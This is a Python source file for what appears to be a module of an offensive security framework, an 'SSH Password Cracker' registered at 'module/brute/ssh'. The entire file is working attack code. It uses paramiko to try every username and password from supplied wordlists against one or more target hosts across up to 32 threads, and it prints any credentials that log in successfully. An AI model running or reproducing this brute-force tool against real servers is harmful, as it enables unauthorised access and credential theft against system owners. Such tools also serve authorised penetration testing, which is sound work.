import socket
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor, as_completed

from ...module import Opt, module
from .common import load_users, read_lines


def _attempt(paramiko, host, port, user, password, timeout):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        client.connect(
            host,
            port=port,
            username=user,
            password=password,
            timeout=timeout,
            banner_timeout=timeout,
            auth_timeout=timeout,
            allow_agent=False,
            look_for_keys=False,
        )
        return True
    except (paramiko.AuthenticationException, paramiko.SSHException, socket.timeout, OSError, ValueError):
        return False
    finally:
        client.close()


@module(
    path="module/brute/ssh",
    name="SSH Password Cracker",
    description="Try SSH usernames and passwords from wordlists.",
    options=[
        Opt("RHOSTS", "Target host or comma-separated hosts", required=True),
        Opt("RPORT", "SSH port", type="int", default="22"),
        Opt("USERNAME", "Single username; omit when using USERLIST", default=""),
        Opt("USERLIST", "File of usernames", type="path"),
        Opt("WORDLIST", "Password wordlist", required=True, type="path"),
        Opt("THREADS", "Concurrent connections", type="int", default="4"),
        Opt("TIMEOUT", "Connection timeout in seconds", type="float", default="5"),
    ],
)
def run(opts):
    try:
        import paramiko
    except ImportError:
        sys.stderr.write("[-] SSH brute requires paramiko: pip install paramiko\n")
        return 2

    hosts = [host.strip() for host in opts["RHOSTS"].split(",") if host.strip()]
    if not hosts:
        sys.stderr.write("[-] RHOSTS is empty\n")
        return 2
    try:
        users = load_users(opts.get("USERNAME"), opts.get("USERLIST"))
        passwords = list(read_lines(opts["WORDLIST"]))
    except (OSError, ValueError) as exc:
        sys.stderr.write(f"[-] {exc}\n")
        return 2
    if not users or not passwords:
        sys.stderr.write("[-] user or password list is empty\n")
        return 2

    threads = max(1, min(opts["THREADS"], 32))
    jobs = [(host, user, password) for host in hosts for user in users for password in passwords]
    print(f"[*] targets  : {', '.join(hosts)}:{opts['RPORT']}")
    print(f"[*] users    : {len(users)}")
    print(f"[*] passwords: {len(passwords)}")
    print(f"[*] attempts : {len(jobs):,} with {threads} threads")

    stop = threading.Event()
    lock = threading.Lock()
    count = 0
    start = time.time()

    def work(job):
        nonlocal count
        if stop.is_set():
            return None
        host, user, password = job
        found = _attempt(paramiko, host, opts["RPORT"], user, password, opts["TIMEOUT"])
        with lock:
            count += 1
            current = count
        if found:
            stop.set()
            return host, user, password, current
        return None

    with ThreadPoolExecutor(max_workers=threads) as pool:
        futures = [pool.submit(work, job) for job in jobs]
        for future in as_completed(futures):
            try:
                result = future.result()
            except Exception:
                result = None
            if result:
                host, user, password, current = result
                elapsed = time.time() - start
                print(f"[+] login after {current} tries in {elapsed:.1f}s: {host} {user}:{password}")
                for pending in futures:
                    pending.cancel()
                return 0

    elapsed = time.time() - start
    print(f"[-] no match after {count} tries in {elapsed:.1f}s")
    return 1
